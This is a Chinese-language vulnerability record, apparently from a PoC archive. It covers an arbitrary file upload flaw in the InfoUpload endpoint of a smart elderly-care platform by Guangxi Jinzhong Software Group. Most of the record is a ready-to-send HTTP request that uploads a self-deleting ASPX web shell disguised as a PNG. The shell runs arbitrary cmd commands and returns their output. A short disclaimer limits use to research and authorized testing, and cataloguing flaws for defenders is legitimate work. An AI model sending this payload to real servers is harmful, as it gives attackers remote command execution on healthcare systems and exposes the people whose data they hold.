---
title: 广西金中软件集团有限公司智慧医养服务平台InfoUpload存在任意文件上传漏洞
cve: ''
severity: 严重
type: 任意文件上传
vendor: ''
product: 广西金中软件集团有限公司智慧医养服务平台
published: '2025-09-09'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10184.html
biupoc_url: https://poc.biu.life/ti/iseyg-jnbf72vmq5hWb5XI3yIVGJaHPkuHicYj5k8PeoKeA5o_znThwY7lP2ZJ_1TsPGlgxw5thdwcOi1UBIoXiLOelfaeX-HBpILJuk6xm8JA6laBEVjsOXwV2r3YN8aKPATquLxPIp4zGuIbybmlPASn-6yLDHcov46rqNRQ
references:
- https://ddpoc.com/DVB-2025-10184.html
- https://www.ddpoc.com/DVB-2025-8968.html
- https://ddpoc.com/DVB-2025-10190.html
- https://www.ddpoc.com/DVB-2025-10191.html
- https://cn-sec.com/archives/3860772.html
- https://github.com/Ice-001/POC-eeeeeeeeee-code
- https://wiki.shikangsi.com/profile/1441/
---

# 广西金中软件集团有限公司智慧医养服务平台InfoUpload存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iseyg-jnbf72vmq5hWb5XI3yIVGJaHPkuHicYj5k8PeoKeA5o_znThwY7lP2ZJ_1TsPGlgxw5thdwcOi1UBIoXiLOelfaeX-HBpILJuk6xm8JA6laBEVjsOXwV2r3YN8aKPATquLxPIp4zGuIbybmlPASn-6yLDHcov46rqNRQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：任意文件上传
- **影响产品**：广西金中软件集团有限公司智慧医养服务平台
- **收录日期**：2025-09-09
- **PoC 状态**：Public

## 描述

广西金中软件集团有限公司智慧医养服务平台InfoUpload存在任意文件上传漏洞，攻击者可通过该漏洞获取服务器权限。

## PoC

```http
POST /WebData/InfoUpload HTTP/1.1
Host: 
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryFfJZ4PlAZBixjELj
Connection: close

------WebKitFormBoundaryFfJZ4PlAZBixjELj
Content-Disposition: form-data; name="file"; filename="1.aspx"
Content-Type: image/png

<%@ Page Language="Jscript" validateRequest="false" %>
<%
var c=new System.Diagnostics.ProcessStartInfo("cmd");
var e=new System.Diagnostics.Process();
var out:System.IO.StreamReader,EI:System.IO.StreamReader;
c.UseShellExecute=false;
c.RedirectStandardOutput=true;
c.RedirectStandardError=true;
e.StartInfo=c;
c.Arguments="/c " + Request.Item["cmd"];
e.Start();
out=e.StandardOutput;
EI=e.StandardError;
e.Close();
Response.Write(out.ReadToEnd() + EI.ReadToEnd());
System.IO.File.Delete(Request.PhysicalPath);
Response.End();%>
------WebKitFormBoundaryFfJZ4PlAZBixjELj--
```

独立文件：[`pocs/2025/2025_广西金中软件集团有限公司智慧医养服务平台infoupload存在任意文件上传漏洞.http`](../../pocs/2025/2025_广西金中软件集团有限公司智慧医养服务平台infoupload存在任意文件上传漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10184.html
- https://ddpoc.com/DVB-2025-10184.html
- https://www.ddpoc.com/DVB-2025-8968.html
- https://ddpoc.com/DVB-2025-10190.html
- https://www.ddpoc.com/DVB-2025-10191.html
- https://cn-sec.com/archives/3860772.html
- https://github.com/Ice-001/POC-eeeeeeeeee-code
- https://wiki.shikangsi.com/profile/1441/
